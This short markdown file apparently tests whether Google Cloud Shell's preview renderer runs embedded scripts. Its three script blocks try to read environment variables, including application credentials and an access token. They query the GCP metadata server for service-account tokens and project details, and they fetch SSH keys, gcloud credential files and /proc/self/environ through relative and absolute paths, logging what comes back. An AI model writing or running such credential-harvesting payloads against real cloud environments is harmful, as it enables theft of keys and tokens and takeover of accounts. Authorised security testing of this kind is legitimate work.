# Cloud Shell Env / Metadata Test

## Test: environment variables via process (Node.js context if applicable)
<script>
// If running in Node.js renderer
try {
  const env = process.env;
  console.log('[ENV] GOOGLE_APPLICATION_CREDENTIALS: ' + env.GOOGLE_APPLICATION_CREDENTIALS);
  console.log('[ENV] CLOUD_SHELL_ACCESS_TOKEN: ' + env.CLOUD_SHELL_ACCESS_TOKEN);
  console.log('[ENV] HOME: ' + env.HOME);
  console.log('[ENV] All keys: ' + Object.keys(env).join(', '));
} catch(e) {
  console.log('[ENV-BLOCKED] process.env not accessible: ' + e.message);
}
</script>

## Test: GCP metadata server from preview context
<script>
const metaEndpoints = [
  'http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token',
  'http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/email',
  'http://metadata.google.internal/computeMetadata/v1/project/project-id',
  'http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token',
];

metaEndpoints.forEach(url => {
  fetch(url, { headers: { 'Metadata-Flavor': 'Google' } })
    .then(r => r.text())
    .then(d => console.log('[METADATA] ' + url.split('/').pop() + ': ' + d.substring(0, 150)))
    .catch(e => console.log('[META-BLOCKED] ' + url.split('/').pop() + ': ' + e.message));
});
</script>

## Test: Cloud Shell specific files
<script>
const sensitiveFiles = [
  '../id_cloudshell',
  '../id_cloudshell.pub',
  '../.config/gcloud/application_default_credentials.json',
  '../.config/gcloud/credentials.db',
  '../.boto',
  '/etc/hosts',
  '/proc/self/environ',
];

sensitiveFiles.forEach(f => {
  fetch(f)
    .then(r => r.text())
    .then(d => console.log('[FILE] ' + f + ': ' + d.substring(0, 100)))
    .catch(e => console.log('[FILE-BLOCKED] ' + f));
});
</script>
